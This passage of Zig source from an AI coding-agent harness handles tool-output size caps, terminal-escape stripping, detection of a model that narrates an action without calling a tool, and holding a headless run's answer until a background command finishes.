        return tool_registry.getArg(call_args, "items") orelse "";
    }
    return extractToolDetail(buf, call_name, call_args);
}

/// Calls that get no running row: a question is a dialog of its own, and a
/// mode switch is not work the user waits on.
fn hasRunningRow(call_name: []const u8) bool {
    return !isAskUserQuestionTool(call_name) and !isModeControlTool(call_name);
}

/// The call is about to run: the REPL shows its row from now on, and the
/// block `emitToolTraceToReporter` (or the refusal) emits for it takes the
/// row's place.
pub fn emitToolStartToReporter(reporter: repl.ProgressReporter, call_name: []const u8, call_args: []const u8) void {
    const begin = reporter.begin_tool_call orelse return;
    if (!hasRunningRow(call_name)) return;
    var detail_buf: [256]u8 = undefined;
    begin(reporter.ctx, call_name, callBlockDetail(&detail_buf, call_name, call_args));
}

/// The call `emitToolStartToReporter` announced is over.
pub fn emitToolEndToReporter(reporter: repl.ProgressReporter, call_name: []const u8, call_args: []const u8) void {
    const end = reporter.end_tool_call orelse return;
    if (!hasRunningRow(call_name)) return;
    var detail_buf: [256]u8 = undefined;
    end(reporter.ctx, call_name, callBlockDetail(&detail_buf, call_name, call_args));
}

/// A call that did not run (the user denied it, a rule or guard refused it,
/// its arguments were rejected) still belongs in the transcript: the call
/// and why it did not run. `output` is what the refusal told the model.
pub fn emitRefusedToolTraceToReporter(reporter: repl.ProgressReporter, call_name: []const u8, call_args: []const u8, output: []const u8) void {
    const emit_refusal = reporter.emit_tool_refusal orelse return;
    var detail_buf: [256]u8 = undefined;
    const detail = if (matchesToolName(call_name, &.{ "file_edit", "Edit", "edit", "file_write", "Write", "write" }))
        clipInto(&detail_buf, tool_registry.getArg(call_args, "path") orelse tool_registry.getArg(call_args, "file_path") orelse "", 120)
    else
        extractToolDetail(&detail_buf, call_name, call_args);
    emit_refusal(reporter.ctx, call_name, detail, output);
}

/// Budget (in chars) that `summarizeToolOutputForHistory` gives a
/// single tool result before it's head+tail-clipped for history.
/// Matches claude-code-main/src/constants/toolLimits.ts
/// DEFAULT_MAX_RESULT_SIZE_CHARS = 50_000. zcode used to cap at 16 KB,
/// which was aggressive enough that e.g. a `grep -n foo src` on a
/// medium-size repo would lose roughly two-thirds of its matches.
/// Raising to 50 KB matches the reference's default and gives tools
/// like Grep, Glob, and Bash room to actually return their full
/// output without forcing the model to re-run them.
pub const TOOL_OUTPUT_HISTORY_CAP: usize = 50_000;

/// Aggregate budget across ALL parallel tool results within a
/// single user-message batch. Ported from claude-code-main/src/
/// constants/toolLimits.ts MAX_TOOL_RESULTS_PER_MESSAGE_CHARS.
/// The per-tool cap above already protects against one single
/// runaway result, but N parallel tools each returning near the
/// per-tool cap can collectively blow the context budget:
///
///   10 parallel tools × 50 KB each = 500 KB in one turn
///
/// The aggregate cap forces the caller to redistribute the
/// budget when multiple tools return medium-sized outputs.
pub const TOOL_OUTPUT_PER_MESSAGE_CAP: usize = 200_000;

/// Max char length for the tool summary strings shown in compact
/// tool cards (tool headers, /usage display, etc.). Matches
/// constants/toolLimits.ts TOOL_SUMMARY_MAX_LENGTH. Separate from
/// the history cap because headers need to be short regardless
/// of how much raw output is kept for the model.
pub const TOOL_SUMMARY_MAX_LENGTH: usize = 50;

pub fn summarizeToolOutputForHistory(allocator: std.mem.Allocator, output: []const u8) ![]u8 {
    return summarizeToolOutputForHistoryWithCap(allocator, output, TOOL_OUTPUT_HISTORY_CAP);
}

/// Same as `summarizeToolOutputForHistory` but with a caller-
/// specified per-result cap. Used by `budgetParallelToolOutputs`
/// below to shrink a parallel-batch's results when the aggregate
/// budget is blown: the caller computes a fair-share cap and then
/// re-summarises each output under that tighter budget.
pub fn summarizeToolOutputForHistoryWithCap(
    allocator: std.mem.Allocator,
    output: []const u8,
    cap: usize,
) ![]u8 {
    const stripped = try stripTerminalControlSequences(allocator, output);
    defer allocator.free(stripped);

    const compressed = try compressProgressOutput(allocator, stripped);
    defer allocator.free(compressed);

    return clipToolOutputForHistory(allocator, compressed, cap);
}

/// Compute the per-call cap that keeps `count` parallel tool
/// results within `TOOL_OUTPUT_PER_MESSAGE_CAP` total. Returns
/// `TOOL_OUTPUT_HISTORY_CAP` when the fair share would exceed it
/// (i.e. few enough parallel tools that each can have the full
/// per-tool budget) so small batches pay no tax. Returns at
/// least 512 bytes so even a 50-tool batch gets something
/// meaningful back from each tool.
pub fn fairShareToolCap(count: usize) usize {
    if (count == 0) return TOOL_OUTPUT_HISTORY_CAP;
    const share = TOOL_OUTPUT_PER_MESSAGE_CAP / count;
    const uncapped = @min(share, TOOL_OUTPUT_HISTORY_CAP);
    return @max(uncapped, 512);
}

fn stripTerminalControlSequences(allocator: std.mem.Allocator, text: []const u8) ![]u8 {
    var out = std_io.StringBuilder.init(allocator);
    defer out.deinit();

    var i: usize = 0;
    while (i < text.len) {
        const ch = text[i];
        if (ch == 0x1b) {
            i += ansiEscapeLength(text[i..]);
            continue;
        }
        if (ch == '\r' or ch == 0x07) {
            i += 1;
            continue;
        }
        if (ch == 0x08) {
            if (out.items().len > 0) _ = out.pop();
            i += 1;
            continue;
        }
        try out.append(ch);
        i += 1;
    }

    return out.toOwnedSlice();
}

fn ansiEscapeLength(text: []const u8) usize {
    if (text.len == 0 or text[0] != 0x1b) return 0;
    if (text.len == 1) return 1;

    const second = text[1];
    if (second == '[') {
        var i: usize = 2;
        while (i < text.len) : (i += 1) {
            const ch = text[i];
            if (ch >= 0x40 and ch <= 0x7e) return i + 1;
        }
        return text.len;
    }
    if (second == ']') {
        var i: usize = 2;
        while (i < text.len) : (i += 1) {
            if (text[i] == 0x07) return i + 1;
            if (text[i] == 0x1b and i + 1 < text.len and text[i + 1] == '\\') return i + 2;
        }
        return text.len;
    }

    return @min(text.len, @as(usize, 2));
}

fn compressProgressOutput(allocator: std.mem.Allocator, text: []const u8) ![]u8 {
    var out = std_io.StringBuilder.init(allocator);
    defer out.deinit();

    var lines = std.mem.splitScalar(u8, text, '\n');
    var blank_run: usize = 0;
    var progress_count: usize = 0;
    var progress_first: []const u8 = "";
    var progress_last: []const u8 = "";

    while (lines.next()) |line| {
        const trimmed = std.mem.trimEnd(u8, line, " \t\r");
        if (looksLikeProgressLogLine(trimmed)) {
            if (progress_count == 0) progress_first = trimmed;
            progress_last = trimmed;
            progress_count += 1;
            continue;
        }

        try flushProgressLines(&out, progress_count, progress_first, progress_last);
        progress_count = 0;
        progress_first = "";
        progress_last = "";

        if (std.mem.trim(u8, trimmed, " \t").len == 0) {
            blank_run += 1;
            if (blank_run > 1) continue;
        } else {
            blank_run = 0;
        }

        try out.appendSlice(trimmed);
        try out.append('\n');
    }

    try flushProgressLines(&out, progress_count, progress_first, progress_last);

    while (out.items().len > 0 and out.items()[out.items().len - 1] == '\n') {
        _ = out.pop();
    }

    return out.toOwnedSlice();
}

fn flushProgressLines(
    out: *std_io.StringBuilder,
    progress_count: usize,
    progress_first: []const u8,
    progress_last: []const u8,
) !void {
    if (progress_count == 0) return;

    try out.appendSlice(progress_first);
    try out.append('\n');

    if (progress_count > 2) {
        try out.writer().print("[... {d} progress updates omitted ...]\n", .{progress_count - 2});
    }

    if (progress_count > 1 and !std.mem.eql(u8, progress_last, progress_first)) {
        try out.appendSlice(progress_last);
        try out.append('\n');
    }
}

fn looksLikeProgressLogLine(line: []const u8) bool {
    if (line.len == 0) return false;

    const progress_verbs = [_][]const u8{
        "pulling",
        "downloading",
        "uploading",
        "fetching",
        "installing",
        "resolving",
    };

    var matched_verb = false;
    for (progress_verbs) |verb| {
        if (containsIgnoreCase(line, verb)) {
            matched_verb = true;
            break;
        }
    }
    if (!matched_verb) return false;

    return std.mem.indexOfScalar(u8, line, '%') != null or
        containsIgnoreCase(line, " kb/") or
        containsIgnoreCase(line, " mb/") or
        containsIgnoreCase(line, " gb/") or
        containsIgnoreCase(line, " eta") or
        containsIgnoreCase(line, " manifest");
}

fn clipToolOutputForHistory(allocator: std.mem.Allocator, text: []const u8, max_len: usize) ![]u8 {
    if (text.len <= max_len) return allocator.dupe(u8, text);

    const head_len = @min(max_len / 3, text.len);
    const gap_note = "\n[... output truncated ...]\n";
    const tail_budget = if (max_len > head_len + gap_note.len) max_len - head_len - gap_note.len else 0;
    const tail_len = @min(tail_budget, text.len - head_len);
    const tail_start = text.len - tail_len;

    return std.fmt.allocPrint(
        allocator,
        "{s}{s}{s}",
        .{ text[0..head_len], gap_note, text[tail_start..] },
    );
}

fn clipInto(out: []u8, text: []const u8, max_len: usize) []const u8 {
    const clipped = if (text.len > max_len) text[0..max_len] else text;
    if (clipped.len <= out.len) {
        @memcpy(out[0..clipped.len], clipped);
        return out[0..clipped.len];
    }
    return clipped;
}

pub fn clipText(text: []const u8, max_len: usize) []const u8 {
    if (text.len <= max_len) return text;
    return text[0..max_len];
}

pub const matchesToolName = parse_helpers.matchesAnyName;

// --- Intent detection ---
//
// `toolCallsSignature` was deleted in 0.11.26 along with the signature-
// match stall branch in agent_runtime; the remaining helpers below
// support the "stalled action" reprompt path (text-only response that
// looks like a promise of next action), which is orthogonal to the
// old signature-based loop detector.

pub fn shouldRepromptForToolCalls(
    user_prompt: []const u8,
    assistant_text: []const u8,
    control: model_output.ControlActions,
) bool {
    if (control.continue_requested) return true;
    // A tool call the model TYPED INTO THE MESSAGE BODY is the most literal
    // form of "announced an action without emitting a tool call" there is:
    // the markup is right there, and the structured tool-call channel is
    // empty. Checked ahead of every phrasing heuristic below because this one
    // needs no interpretation -- the text contains a tool-call token, so the
    // model was mid-call when it ended its turn, whatever words wrapped it.
    //
    // Live-seen on a local GLM model: a turn ended on "...I'll wait for the
    // background task to exit using Monitor.<tool_call>Monitor<arg_key>..."
    // and exited 0 with nothing executed, because the narration heuristics
    // have no notion of literal markup. See core/textual_tool_call.zig.
    if (textual_tool_call.contains(assistant_text)) return true;
    // A pure conversational greeting reply ("Hello! How can I help you
    // today?") is the correct terminal response to "hi" / "hey" / etc.
    // and must not trigger the tool-call reprompt loop -- the heuristic
    // below would otherwise match "How can I help" as a question cue.
    if (looksLikePureGreetingResponse(assistant_text)) return false;
    if (looksLikeConfirmationSeekingResponse(assistant_text)) return true;
    // Blatant "promise of action" narration ("Let me run X", "I'll
    // check Y", "I will look up Z") is a local-model stall pattern
    // that must be reprompted regardless of how the user phrased the
    // request. It covers short confirmations ("ok", "yes", "go ahead")
    // and conversational phrasings ("lets login") that don't match
    // the imperative-verb cues in looksLikeActionRequest.
    if (looksLikeBlatantActionNarration(assistant_text)) return true;
    if (!looksLikeActionRequest(user_prompt)) return false;
    // When user requested action: reprompt if model declared intent without tool calls
    if (looksLikeIncompleteProgressReport(assistant_text)) return true;
    return looksLikeIntentOnlyResponse(assistant_text) or looksLikeInstructionalCommandResponse(assistant_text);
}

/// True when the assistant's reply is a short promise of action
/// ("Let me run X", "I'll check Y", "I will look up Z") with no
/// actual tool call attached. These patterns are unambiguous: the
/// model is announcing intent and stopping, which is the exact stall
/// we need to break. Short-length gate prevents false positives on
/// substantive answers that happen to contain the opener.
pub fn looksLikeBlatantActionNarration(text: []const u8) bool {
    const trimmed = std.mem.trim(u8, text, " \t\r\n");
    // Cap length: a long response is usually a real answer that
    // happens to mention "I'll" somewhere; only short promise-shaped
    // replies are safe to classify as pure narration.
    if (trimmed.len == 0 or trimmed.len > 400) return false;

    const narration_openers = [_][]const u8{
        "let me ",
        "let's ",
        "lets ",
        "i'll ",
        "i’ll ",
        "i will ",
        "i'm going to ",
        "i’m going to ",
        "i am going to ",
        "going to ",
        "i'll go ahead and ",
        "i’ll go ahead and ",
        "i will go ahead and ",
        "let me go ahead and ",
        "i'll now ",
        "i’ll now ",
        "now let me ",
        "okay, let me ",
        "ok, let me ",
        "sure, let me ",
        "sure! let me ",
        "sure, i'll ",
        "sure, i’ll ",
        "sure, i will ",
        "great, i'll ",
        "great, i’ll ",
        "got it, i'll ",
        "got it, i’ll ",
    };
    for (narration_openers) |opener| {
        if (startsWithIgnoreCase(trimmed, opener)) return !declaresStopping(trimmed);
    }
    return false;
}

/// True when a first-person sentence announces that the model is NOT going to
/// act -- "I will stop there", "I'll leave it at that", "Let me hold off".
///
/// The narration heuristic above exists to catch an announcement whose action
/// never followed. An announcement of stopping has no pending action to chase,
/// so nudging it ("you described what you would do but did not emit a tool
/// call") spends a whole extra model round arguing with a model that has
/// already, correctly, ended its turn. The openers are the same words in both
/// cases -- "I will run it" and "I will stop there" both begin "I will " --
/// so the verb has to be looked at, not just the opener.
fn declaresStopping(trimmed: []const u8) bool {
    const stop_cues = [_][]const u8{
        "stop there",
        "stop here",
        "stop now",
        "end here",
        "end there",
        "leave it there",
        "leave it at that",
        "leave this here",
        "not proceed",
        "not continue",
        "not go further",
        "hold off",
        "wait for your",
        "wait for you",
        "defer to you",
    };
    for (stop_cues) |cue| {
        if (containsIgnoreCase(trimmed, cue)) return true;
    }
    return false;
}

/// True when the assistant reply announces upcoming clarifying
/// questions ("Before diving in, I need to clarify a few things",
/// "I have a few questions before we start") but never actually
/// lists them: the text contains no question mark at all. Live-seen
/// with Claude Sonnet 4-6 on complex build requests -- the model
/// drops the announcement and ends the turn, leaving the user with
/// nothing concrete to answer. We treat this as a stall: nudge the
/// model to either list the questions or skip the clarification
/// and start working.
///
/// A response that DOES contain a "?" is a real question turn and
/// must NOT match -- that is a legitimate end-of-turn state.
pub fn looksLikeQuestionStall(text: []const u8) bool {
    const trimmed = std.mem.trim(u8, text, " \t\r\n");
    // Cap length to avoid matching a long answer that incidentally
    // mentions clarifying. Real stalls are short ("Before diving in,
    // I need to clarify a few things to build this right." is 65 chars).
    if (trimmed.len == 0 or trimmed.len > 500) return false;
    // A real question response carries at least one "?". If the
    // model wrote a question mark, it asked something concrete --
    // not the announce-and-stop pattern this guards against.
    if (std.mem.indexOfScalar(u8, trimmed, '?') != null) return false;

    const stall_cues = [_][]const u8{
        // "Before X, I..." openers (intent without follow-through).
        "before diving in",
        "before we begin",
        "before we start",
        "before i start",
        "before i begin",
        "before i build",
        "before i can build",
        "before building",
        "before getting started",
        "before we get started",
        // "I need to ..." patterns.
        "i need to clarify",
        "i'll need to clarify",
        "i’ll need to clarify",
        "i will need to clarify",
        "i need to ask",
        "i'll need to ask",
        "i’ll need to ask",
        "i need more information",
        "i need more info",
        "i need to understand",
        "i need to make sure",
        "i need clarification",
        // "I need a/some/few details" patterns (rephrasings the model
        // emitted after the first nudge in the 0.11.72 live test).
        "i need a few details",
        "i need some details",
        "i need details",
        "i need more details",
        "i need a few clarifications",
        "i need some clarifications",
        "need a few details before",
        "need details before",
        "few details before",
        // "I have ... questions" patterns.
        "i have a few questions",
        "i have some questions",
        "i have questions",
        "a few questions",
        "a few clarifying questions",
        "a few things to clarify",
        "a few things i need to know",
        // "Let me clarify/ask" patterns.
        "let me clarify",
        "let's clarify",
        "let me ask",
        // Build-intent narration ("to build exactly what you need",
        // "to build this correctly", "to make sure i build" -- all
        // close out the announcement without a question or tool call).
        "to build this correctly",
        "to build exactly what you need",
        "to make sure i build",
        "to build this right",
    };
    for (stall_cues) |cue| {
        if (containsIgnoreCase(trimmed, cue)) return true;
    }
    return false;
}

/// True when the assistant reply is a short, self-contained greeting
/// such as "Hello!", "Hi there! How can I help?", "Hey, what do you
/// want to work on?". A greeting reply is a valid end-of-turn response
/// to a conversational opener; zcode must not try to drag the model
/// into emitting tool_calls for it.
///
/// Scope: short (<=240 chars), starts with a greeting token. Anything
/// longer is almost certainly a substantive answer whose greeting
/// prefix is incidental.
fn looksLikePureGreetingResponse(text: []const u8) bool {
    const trimmed = std.mem.trim(u8, text, " \t\r\n");
    if (trimmed.len == 0 or trimmed.len > 240) return false;

    const greeting_starts = [_][]const u8{
        "hello",
        "hi!",
        "hi,",
        "hi.",
        "hi ",
        "hi\n",
        "hi\t",
        "hey!",
        "hey,",
        "hey.",
        "hey ",
        "hey\n",
        "hey\t",
        "greetings",
        "good morning",
        "good afternoon",
        "good evening",
        "howdy",
        "welcome",
    };
    for (greeting_starts) |g| {
        if (startsWithIgnoreCase(trimmed, g)) return true;
    }
    return false;
}

pub fn shouldAutoContinueAfterToolRound(
    assistant_text: []const u8,
    control: model_output.ControlActions,
) bool {
    if (control.continue_requested) return true;

    const trimmed = std.mem.trim(u8, assistant_text, " \t\r\n");
    if (trimmed.len == 0) return true;
    if (looksLikeConfirmationSeekingResponse(trimmed)) return true;
    return looksLikeIncompleteProgressReport(trimmed);
}

pub fn isMutationBlockedTrace(output: []const u8) bool {
    return containsIgnoreCase(output, "sandbox blocks mutating shell commands") or
        containsIgnoreCase(output, "read-only sandbox blocks mutations") or
        containsIgnoreCase(output, "planning mode. Use read-only tools only");
}

pub fn isTimedProgressTrace(output: []const u8) bool {
    if (!containsIgnoreCase(output, "[timeout=")) return false;
    return looksLikeProgressLogLine(output) or
        containsIgnoreCase(output, "progress updates omitted") or
        containsIgnoreCase(output, "pulling manifest") or
        containsIgnoreCase(output, "downloading") or
        containsIgnoreCase(output, "uploading") or
        containsIgnoreCase(output, "fetching");
}

pub fn shouldAutoContinueAfterTimedProgressRound(
    assistant_text: []const u8,
    control: model_output.ControlActions,
) bool {
    if (control.continue_requested) return true;

    const trimmed = std.mem.trim(u8, assistant_text, " \t\r\n");
    if (trimmed.len == 0) return true;
    if (looksLikeCompletionReport(trimmed)) return false;
    if (looksLikeUnnecessaryTimeoutChoice(trimmed)) return true;
    if (looksLikeConfirmationSeekingResponse(trimmed)) return true;
    if (looksLikeIncompleteProgressReport(trimmed)) return true;
    return false;
}

pub fn shouldAutoContinueAfterBackgroundTaskRound(
    assistant_text: []const u8,
    control: model_output.ControlActions,
) bool {
    if (control.continue_requested) return true;

    const trimmed = std.mem.trim(u8, assistant_text, " \t\r\n");
    if (trimmed.len == 0) return true;
    if (looksLikeCompletionBlocker(trimmed)) return false;
    return true;
}

/// Inputs to `shouldHoldFinalAnswerForBackgroundCommand`.
pub const BackgroundHoldState = struct {
    /// An interactive session is told when a background command exits: the
    /// REPL ingests the task-notification log and prints each event. Holding a
    /// turn open there would be a hang the user can see no reason for.
    interactive: bool,
    /// Nesting depth of the runtime. The documented wait is for "a command
    /// that the main conversation started"; a background subagent's commands
    /// are stopped when the run exits instead.
    depth: u8,
    /// How many `run_in_background` commands this process has started and not
    /// yet seen exit (`core/detached_commands.pending().adopted`).
    adopted_pending: u32,
    /// How many times this run has already held its answer back for one.
    attempts: u8,
    /// False when the round cannot call tools at all, so the extra turn could
    /// not inspect anything.
    allow_tools: bool,
};

/// Will THIS run hold its final answer back for a `run_in_background` command
/// and take one more turn with the outcome?
///
/// The one place the run shape is decided, because two surfaces depend on it
/// and they drifted: `shouldHoldFinalAnswerForBackgroundCommand` gates the
/// hold on it, and the start envelope
/// (`tools/tool_dispatch.renderManagedBackgroundShellStart`) promises the turn
/// to the model. While the envelope said it unconditionally, an interactive
/// REPL and every subagent were told a turn was coming that never came.
///
///   * Non-interactive only. An interactive session is told as each command
///     exits -- the REPL ingests the task-notification log and paints the
///     event -- so holding the turn there would be a hang with no visible
///     cause.
///   * Depth 0 only: the documented wait is for "a command that the main
///     conversation started".
pub fn runCollectsBackgroundOutcome(interactive: bool, depth: u8) bool {
    return !interactive and depth == 0;
}

/// How many times one run may hold its final answer back for a background
/// command. Two: one for the command the model launched, and one for a command
/// the follow-up turn itself starts (a watcher, a re-run). A third would be a
/// loop rather than a safety net.
pub const max_background_holds: u8 = 2;

/// Should the loop refuse this final answer, wait for the background commands
/// this run started, and take one more turn with the outcome?
///
/// Documented behaviour (headless, "Background tasks at exit"): "for a command
/// that the main conversation started ... the run waits until the command
/// exits or reaches its time limit. Claude then takes one more turn with the
/// outcome."
///
/// bench-r19 background-process is why this reads LIVE state instead of "did
/// the previous round start a background task". The model launched the build
/// in round 1, ran one unrelated command in round 2, and answered in round 3 --
/// so the previous-round flag was already false at the only moment it
/// mattered, the net never fired, and the answer described a build nobody had
/// watched finish.
pub fn shouldHoldFinalAnswerForBackgroundCommand(
    state: BackgroundHoldState,
    assistant_text: []const u8,
    control: model_output.ControlActions,
) bool {
    if (!runCollectsBackgroundOutcome(state.interactive, state.depth)) return false;
    if (state.adopted_pending == 0) return false;
    if (state.attempts >= max_background_holds) return false;
    if (!state.allow_tools) return false;
    if (!shouldAutoContinueAfterBackgroundTaskRound(assistant_text, control)) return false;
    // A command that is MEANT to keep running has no outcome to collect, and
    // this is the canonical use of `run_in_background`: a dev server, a watch
    // build, a worker. Holding the answer back for one of those waits for an
    // exit that would itself be the failure -- which is how
    // `-p "start the dev server and tell me the port"` turned into minutes of
    // silence instead of ten seconds.
    if (looksLikeBackgroundCommandLeftRunningOnPurpose(assistant_text)) return false;
    return true;
}

/// How many turns a HEADLESS DRIVER may add to a run because the background
/// work it started finished. One, straight off the sentence: "the run waits
/// until the command exits or reaches its time limit. Claude then takes one
/// more turn with the outcome."
///
/// Deliberately not `max_background_holds`. That cap belongs to the in-loop
/// hold, which refuses a final answer and re-rounds inside the SAME turn, and
/// gets two tries because the second round may itself start a command. This
/// one counts whole extra TURNS, each of which prints its own result line with
/// `text` output, so a chain of them would turn one documented follow-up into
/// an unbounded conversation nobody asked for.
pub const max_background_follow_up_turns: u8 = 1;

/// Will the run take one more turn now that the turn the caller asked for is
/// over and a `run_in_background` command it started is still pending?
///
/// Documented behaviour (headless, "Background tasks at exit"): "for a command
/// that the main conversation started, for example a dev server or a watch
/// build, the run waits until the command exits or reaches its time limit.
/// Claude then takes one more turn with the outcome", and -- for what that
/// turn is then worth to a caller -- "When background work starts another
/// turn, the run prints each turn's result with the default `text` output and
/// the last turn's result with `json` output."
///
/// The same predicate as the in-loop hold, on purpose: the two surfaces decide
/// the identical question ("is there an outcome here worth another turn?") and
/// the only honest difference is the cap. In particular a command the model
/// reported as deliberately LEFT RUNNING -- a dev server, a watcher -- still
/// buys no turn, because waiting for its exit waits for the failure case.
///
/// `control` is `.{}` rather than a parameter because a driver has no parsed
/// round to read a `continue` request off: the turn it is following up on has
/// already ended.
pub fn shouldTakeBackgroundFollowUpTurn(
    state: BackgroundHoldState,
    assistant_text: []const u8,
) bool {
    if (state.attempts >= max_background_follow_up_turns) return false;
    return shouldHoldFinalAnswerForBackgroundCommand(state, assistant_text, .{});
}

/// Does this final answer report a background command as deliberately LEFT
/// RUNNING, rather than promise a result the model has not read?
///
/// The distinction the hold needs and did not have. Both shapes say "running
/// in the background", so the phrase itself decides nothing; what decides is
/// whether the sentence defers to a later reading. A deferral wins outright,
/// because the round-18 failure -- "The build is running in the background ...
/// I'll confirm the result once the build finishes" -- carries service wording
/// and a promise in the same breath, and it is the promise that must be
/// answered.
pub fn looksLikeBackgroundCommandLeftRunningOnPurpose(assistant_text: []const u8) bool {
    const trimmed = std.mem.trim(u8, assistant_text, " \t\r\n");
    if (trimmed.len == 0) return false;
    if (promisesAnUnreadBackgroundResult(trimmed)) return false;

    // Three ways of saying the same thing: the command running IS the answer.
    const service_markers = [_][]const u8{
        // Said in so many words.
        "left it running",
        "leave it running",
        "leaving it running",
        "left running",
        "keep it running",
        "keeps running",
        "keep running",
        "stays running",
        "still running as requested",
        "continues to run",
        "continues running",
        // A reachable service is the deliverable.
        "listening on",
        "serving on",
        "is serving",
        "available at http",
        "reachable at http",
        "on http://localhost",
        "on port",
        "server is running",
        "server is up",
        "dev server is",
        // A watcher is the deliverable.
        "watching for changes",
        "watch mode",
        "rebuilds on every change",
        "watcher is running",
    };
    for (service_markers) |marker| {
        if (containsIgnoreCase(trimmed, marker)) return true;
    }
    return false;
}

/// Does this answer defer the command's result to a reading it has not done?
///
/// This is the sentence the hold exists for. The model ends its turn on it, so
/// in a one-shot run nothing ever keeps the promise unless the loop takes the
/// extra turn itself.
fn promisesAnUnreadBackgroundResult(text: []const u8) bool {
    const promises = [_][]const u8{
        "i'll confirm",      "i will confirm",
        "i'll report",       "i will report",
        "i'll let you know", "i will let you know",
        "i'll update you",   "i will update you",
        "i'll check back",   "i will check back",
        "i'll verify",       "i will verify",
        "report back",       "confirm the result",
        "once it finishes",  "once it completes",
        "once the build",    "once the command",
        "when it finishes",  "when it completes",
        "after it finishes", "after it completes",
        "whether the build", "whether the command",
    };
    for (promises) |phrase| {
        if (containsIgnoreCase(text, phrase)) return true;
    }
    return false;
}

pub fn isBackgroundTaskTool(name: []const u8, output: []const u8) bool {
    return matchesToolName(name, &.{ "TaskRun", "task_run" }) or
        (matchesToolName(name, &.{ "shell", "Bash", "bash" }) and containsIgnoreCase(output, "[background_task_started=true]"));
}

pub fn isStrictViolationTrace(trace: ToolTrace) bool {
    if (trace.executed) return false;
    if (trace.approval_state == .blocked or trace.approval_state == .denied) return true;
    if (containsIgnoreCase(trace.output, "[interactive_reroute=true]")) return false;
    if (containsIgnoreCase(trace.output, "[redirect_tool=true]")) return false;
    if (containsIgnoreCase(trace.output, "[invalid_input=true]")) return false;
    return false;
}

pub fn isBackgroundTaskFollowupTool(name: []const u8) bool {
    return matchesToolName(name, &.{ "task_poll", "TaskGet", "task_get", "TaskOutput", "task_output" });
}

pub fn isVerificationTool(name: []const u8, args: []const u8) bool {
    if (matchesToolName(name, &.{ "RunTests", "run_tests", "GitDiff", "git_diff", "git_status", "task_poll", "TaskOutput", "task_output", "TaskGet", "task_get" })) {
        return true;
    }
    if (matchesToolName(name, &.{ "shell", "Bash", "bash" })) {
        const command = tool_registry.getArg(args, "command") orelse args;
        return looksLikeVerificationCommand(command);
    }
    return false;
}

pub fn toolLikelyMutatedWorkspace(name: []const u8, args: []const u8) bool {
    if (matchesToolName(name, &.{ "file_write", "Write", "write", "file_edit", "Edit", "edit", "git_apply", "GitCommit", "git_commit", "OpenPR", "open_pr", "Move", "move", "Copy", "copy", "Delete", "delete", "NotebookEdit", "notebook_edit" })) {
        return true;
    }
    if (matchesToolName(name, &.{ "shell", "Bash", "bash" })) {
        const command = tool_registry.getArg(args, "command") orelse args;
        return looksLikeMutatingCommand(command);
    }
    return false;
}

pub fn toolActionSucceeded(name: []const u8, args: []const u8, output: []const u8) bool {
    const effective = canonicalToolNameForArgs(name, args);
    if (!isConcreteActionTool(effective, args)) return true;

    if (matchesToolName(effective, &.{ "shell", "Bash", "bash", "RunTests", "run_tests" })) {
        return shellLikeOutputSucceeded(output);
    }

    if (matchesToolName(effective, &.{ "file_edit", "Edit", "edit" })) {
        return startsWithIgnoreCase(output, "edit ok:");
    }
    if (matchesToolName(effective, &.{ "MultiEdit", "multi_edit", "file_multi_edit" })) {
        return startsWithIgnoreCase(output, "multi_edit ok:");
    }
    if (matchesToolName(effective, &.{ "file_write", "Write", "write" })) {
        return startsWithIgnoreCase(output, "created ") or
            startsWithIgnoreCase(output, "rewrote ") or
            startsWithIgnoreCase(output, "appended to ");
    }
    if (matchesToolName(effective, &.{"git_apply"})) {
        return startsWithIgnoreCase(output, "patch applied");
    }
    if (matchesToolName(effective, &.{ "Move", "move" })) {
        return startsWithIgnoreCase(output, "moved ");
    }
    if (matchesToolName(effective, &.{ "Copy", "copy" })) {
        return startsWithIgnoreCase(output, "copied ");
    }
    if (matchesToolName(effective, &.{ "Delete", "delete" })) {
        return startsWithIgnoreCase(output, "deleted ");
    }
    if (matchesToolName(effective, &.{ "GitCommit", "git_commit" })) {
        return !outputLooksLikeFailure(output) and containsIgnoreCase(output, "[git commit]");
    }
    if (matchesToolName(effective, &.{ "OpenPR", "open_pr" })) {
        return !outputLooksLikeFailure(output);
    }

    return !outputLooksLikeFailure(output);
}

/// The `is_error` flag for the `tool_result` block that answers one call.
///
/// The docs are specific about what the flag means: "When a client tool fails
/// or a call is invalid, send a `tool_result` block with `is_error` set to
/// true", and a result must be sent "even if the tool failed". So three
/// distinct things set it, and nothing else does:
///
///   * a permission gate refused the call (`denied` / `blocked`),
///   * the call never ran (a dispatch-layer throw, an unknown tool, invalid
///     input -- `executed == false`),
///   * the call ran and reported failure in its own output. That last one is
///     `toolActionSucceeded`'s existing judgment, which already knows that a
///     `diff` exiting 1 means "files differ" and not "error", while a `cat`
///     exiting 1 does mean error.
///
/// A result that merely found nothing -- `grep` with no matches, an empty Glob
/// -- is NOT an error: the call did exactly what it was asked.
pub fn traceIsError(trace: ToolTrace) bool {
    if (trace.approval_state == .denied or trace.approval_state == .blocked) return true;
    if (!trace.executed) return true;
    // A tool that has its OWN error channel is believed over any heuristic
    // read of its text. Two of them exist:
    //
    //   * `trace.tool_error` -- an MCP server's `isError: true`. The server
    //     said the call failed; the prose it failed with is the server's, and
    //     no marker or phrase list can be expected to recognise it.
    //   * `tools/tool_error.marker` -- a built-in tool's leading
    //     `[tool_error=true]` line. A Grep whose PATTERN the engine rejected
    //     is the case this exists for: the output is a diagnostic, and
    //     reporting it as a successful search reads to the model as "the text
    //     is not there", which is the exact mistake the Grep docs warn about.
    //
    // Both are checked before `toolActionSucceeded`, which waves read-only
    // tools through, and before the failure-marker prefix scan, whose list
    // knows nothing of either signal.
    if (trace.tool_error) return true;
    if (tool_error_mod.isError(trace.output)) return true;
    if (!toolActionSucceeded(trace.name, trace.args, trace.output)) return true;
    // `toolActionSucceeded` only judges concrete ACTION tools and waves
    // everything else through, so a read-only tool that refused its target --
    // `Read` on a missing path, on a directory, on a binary extension -- came
    // back looking like a success. Those tools announce the refusal by opening
    // their output with a failure marker. The substring half of the failure
    // heuristic stays out of it: a Grep whose matched line happens to read
    // "deploy failed: timeout" is a successful search, not a failed tool.
    return outputStartsWithFailureMarker(trace.output);
}

fn shellLikeOutputSucceeded(output: []const u8) bool {
    if (containsIgnoreCase(output, "[invalid_input=true]") or
        containsIgnoreCase(output, "[interactive_reroute=true]") or
        containsIgnoreCase(output, "[redirect_tool=true]") or
        containsIgnoreCase(output, "\"termination\":\"timeout\"") or
        containsIgnoreCase(output, "\"termination\":\"cancelled\"") or
        containsIgnoreCase(output, "\"termination\":\"nonstandard\"") or
